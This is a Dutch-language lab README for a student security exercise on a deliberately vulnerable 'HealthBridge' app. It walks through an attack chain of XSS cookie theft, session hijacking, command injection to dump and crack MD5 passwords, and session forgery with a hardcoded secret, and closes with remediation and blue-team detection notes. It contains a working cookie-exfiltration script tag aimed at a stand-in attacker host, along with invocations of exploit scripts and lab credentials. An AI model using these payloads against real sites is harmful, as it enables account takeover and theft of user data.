# Session capture — XSS → cookie theft → session hijacking

**Scenario-uitbreiding PHANTOM-MED** · HealthBridge-lab · Security Expert (PXL)

Deze module demonstreert hoe een aanvaller de **session token** van een
inloggende gebruiker buitmaakt en daarmee diens account overneemt.

> **Over de term "Man-in-the-Middle"** — een klassieke MitM zet zich op het
> *netwerk* tussen gebruiker en server (TLS-interceptie met bv. mitmproxy +
> een geïnstalleerd certificaat). Omdat dat een geprepareerde client vereist,
> demonstreren we hier de **applicatie-laag-variant** die hetzelfde doel bereikt
> en volledig reproduceerbaar is: een **stored XSS**-payload die de session-cookie
> onderschept zodra het slachtoffer de pagina laadt. Het eindresultaat is identiek
> aan een MitM die een sessiecookie afvangt: sessieovername zonder wachtwoord.
> (Aanvullend: de lab-app draait lokaal over **HTTP**, dus de cookie reist in
> plaintext — op een gedeeld netwerk is hij ook met Wireshark/mitmproxy af te
> luisteren. Dat is het echte MitM-verband.)

---

## De twee ingebouwde kwetsbaarheden die dit mogelijk maken

| # | Kwetsbaarheid | Locatie | OWASP / CWE |
|---|---------------|---------|-------------|
| 0 | **Reflected XSS** — de `msg`-parameter op de loginpagina wordt ongeëscaped teruggegeven (door ZAP gevonden) | `app.py` (`/login`) + `login.html` | A03 / CWE-79 |
| 1a | **Stored XSS (banner)** — `/announcement` slaat een site-brede mededeling onbewerkt op en rendert die met `\| safe` op de **login- én dashboardpagina** | `app.py` (`/announcement`) + `login.html`/`dashboard.html` | A03 / CWE-79 |
| 1b | **Stored XSS (notes)** — `/notes` slaat invoer onbewerkt op en rendert met `\| safe` | `app.py` (`/notes`) + `templates/notes.html` | A03 / CWE-79 |
| 2 | **Session-cookie zonder HttpOnly** — leesbaar via `document.cookie` | `app.py` (`SESSION_COOKIE_HTTPONLY = False`) | A05 / CWE-1004 |

> **Twee injectiepunten.** De **banner** (`/announcement`) is het sterkste voor dit
> scenario: de payload verschijnt op de loginpagina en het dashboard, dus de
> cookie wordt opgevangen **precies wanneer een slachtoffer inlogt**. De **notes**-
> vector werkt wanneer het slachtoffer de berichtenpagina opent.

Zonder (2) zou JavaScript de session-cookie niet kunnen lezen — HttpOnly is dus
precies de verdediging die hier ontbreekt.

---

## De aanvalsketen

```
1. Aanvaller plaatst op /notes een bericht met een verborgen <script>
      <script>new Image().src="http://AANVALLER:9000/steal?c="+encodeURIComponent(document.cookie)</script>
2. Slachtoffer logt in en opent /notes
3. De browser van het slachtoffer voert het script uit
      -> document.cookie (session token) wordt naar de aanvaller gestuurd
4. Aanvaller zet de buitgemaakte cookie in zijn eigen browser
      -> ingelogd als het slachtoffer, zonder wachtwoord
```

MITRE ATT&CK: **T1539** (Steal Web Session Cookie), **T1550.004** (Use Alternate
Authentication Material: Web Session Cookie), **T1059.007** (JavaScript).

---

## Geautomatiseerde demo (één commando)

```bash
cd red-team/tools
pip install -r requirements.txt
python mitm_demo.py --url http://localhost:8080
```

Dit start een in-process cookie-catcher, plant de payload, simuleert het
slachtoffer, vangt de cookie op en bewijst de overname. Voorbeeld:

```
[1] AANVALLER plant stored-XSS payload via /notes
[2] SLACHTOFFER 'dr.peeters' logt in en opent /notes
[3] [CATCHER] cookie ontvangen: session=eyJ1c2VyIjoiZHIucGVldGVycyJ9...
[4] /dashboard: HTTP 200 — ingelogd als: dr.peeters
    [+] Sessie overgenomen: aanvaller is nu 'dr.peeters' zonder wachtwoord.
```

---

## De volledige keten: scan → vind XSS → capture bij login

1. **Scan** met OWASP ZAP (zie `red-team/scanning/README.md`). Het rapport toont
   **Cross Site Scripting (Reflected)** op de `msg`-parameter van de loginpagina.
   *(SQL Injection staat op PASS — die is verholpen.)*
2. **Gebruik** die XSS: `live_capture.py --vector reflected` maakt een geprepareerde
   login-link met de payload.
3. **Capture**: zodra het slachtoffer via die link inlogt, stuurt de payload de
   session-cookie naar de catcher en neemt de aanvaller de sessie over.

## Live demo — script wacht op een echte login (aanbevolen voor de video)

`live_capture.py` start de catcher en **wacht** tot een echt slachtoffer inlogt.
Zodra de cookie binnenkomt, neemt de aanvaller de sessie automatisch over.

```bash
cd red-team/tools

# Reflected-vector (standaard, = de door ZAP gevonden XSS): geprepareerde login-link
python live_capture.py --url http://localhost:8080 --vector reflected

# Banner-vector: stored XSS in de mededeling; vuurt op login + dashboard
python live_capture.py --url http://localhost:8080 --vector banner

# Notes-vector: stored XSS; vuurt wanneer het slachtoffer /notes opent
python live_capture.py --url http://localhost:8080 --vector notes
```

**Reflected (de scan-bevinding):** het script print een link als
`http://localhost:8080/login?msg=<payload>`. Stuur die naar het slachtoffer; wanneer
het in dat venster **inlogt**, onderschept de payload het inloggen, stuurt de
session-cookie naar de catcher (alleen de cookie, niet het wachtwoord) en de
aanvaller is binnen.

**Banner (stored):** plant de payload in de mededeling-banner; open daarna de app
in een (incognito-)venster en **log in** — zodra het dashboard laadt, wordt de
cookie opgevangen.

```
[1] Catcher luistert op 0.0.0.0:9000 (payload-doel: http://localhost:9000/steal)
[2] XSS-payload geplant via /notes
[3] WACHTEN... Log nu in een browser in als een slachtoffer en open 'Berichten'.
    wachten op login... (4s)
[+] COOKIE OPGEVANGEN van 127.0.0.1
    session = eyJ1c2VyIjoiYWRtaW4ifQ...
    inhoud  = {'user': 'admin'}
    [+] SESSIE OVERGENOMEN — ingelogd als 'admin' zonder wachtwoord.
```

Terwijl het script wacht: open **http://localhost:8080** in een (incognito-)venster,
log in als bv. `admin` / `admin123`, en klik op **Berichten**. Het script vangt
dan de cookie op en neemt de sessie over.

Opties: `--catcher-host <ip>` als het slachtoffer op een andere machine zit,
`--no-plant` als de payload er al staat, `--keep` om te blijven luisteren,
`--timeout <sec>` voor een maximale wachttijd.

---

## Handmatige live demo met een echte browser

1. **Start de catcher** (aanvallersserver):
   ```bash
   python cookie_catcher.py --port 9000
   ```
2. **Aanvaller plant de payload** — log in op de app, ga naar **Berichten**
   (`/notes`) en plaats dit bericht:
   ```html
   <script>new Image().src="http://localhost:9000/steal?c="+encodeURIComponent(document.cookie)</script>
   ```
3. **Slachtoffer** — log (in een ander/incognito-venster) in als bv.
   `dr.peeters` / `Peeters!456` en open **Berichten**.
4. In de terminal van de catcher verschijnt `[CAPTURED] session=...`.
5. **Aanvaller hergebruikt** de cookie: DevTools → Application → Cookies →
   waarde van `session` vervangen door de buitgemaakte waarde → refresh.
   Je bent nu ingelogd als het slachtoffer.

---

## Vervolg: van sessie naar volledige credential-dump

Met de buitgemaakte sessie (of geldige creds) zet de aanval zich voort op de
app-laag — zonder de cloud te raken:

```bash
# 2. Command injection op /diagnostics -> RCE -> dump users-tabel -> kraak MD5
python cmd_exploit.py --url http://localhost:8080 --cookie <buitgemaakte_session> --crack wordlist.txt
#    of met geldige creds:
python cmd_exploit.py --url http://localhost:8080 --login admin:admin123 --crack wordlist.txt

# los kraken van een eerder gedumpt bestand (gelijk aan: hashcat -m 0)
python hash_cracker.py users_dump.txt wordlist.txt
```

`/diagnostics` plakt gebruikersinvoer in een shell (`CWE-78`). We injecteren een
tweede commando dat de `users`-tabel uitleest; de wachtwoorden staan als
**ongezouten MD5** (`CWE-916`) en worden met de woordenlijst gekraakt
(7/7 accounts). MITRE: **T1059** (Command & Scripting Interpreter),
**T1110.002** (Password Cracking).

### Extra: session forgery via het hardcoded secret

```bash
python session_demo.py --secret healthbridge2024 --user admin --url http://localhost:8080
```
Omdat `secret_key` hardcoded is (`CWE-798`), kan een geldige admin-cookie worden
gesigneerd **zonder** eerst een sessie te stelen.

---

## Remediatie

| Kwetsbaarheid | Fix |
|---------------|-----|
| Session-cookie leesbaar door JS | `app.config['SESSION_COOKIE_HTTPONLY'] = True` (+ `SECURE` en `SAMESITE='Lax'`) |
| Reflected & stored XSS | Invoer escapen — verwijder `\| safe`; Jinja autoescaping aan laten |
| Command injection | Geen shell: `subprocess.run([...])` met argumentlijst + input-allowlist |
| Zwakke wachtwoord-hashing | bcrypt/Argon2 met per-gebruiker salt i.p.v. ongezouten MD5 |
| Hardcoded secret | `secret_key` uit Key Vault / env var, nooit in code |
| Cookie over HTTP | `SESSION_COOKIE_SECURE = True` + HTTPS afdwingen (App Service `httpsOnly`) |
| Verdediging in de diepte | Content-Security-Policy-header die inline scripts blokkeert |

---

## Detectie (blue team)

- **Netwerk/Sentinel:** uitgaande requests van cliënten naar een onbekend
  `/steal`-endpoint of een externe host met een `c=`-parameter die op een cookie lijkt.
- **App-logs:** `<script>`/`onerror=`/`document.cookie` in `/notes`-POSTs
  (sluit aan bij KQL-regel 09, uit te breiden met een XSS-patroon).
- **Preventie-signaal:** CSP-violations in `report-uri`.

> ⚠️ Alle bestanden in deze map zijn uitsluitend voor de eigen, geautoriseerde
> HealthBridge-labomgeving.
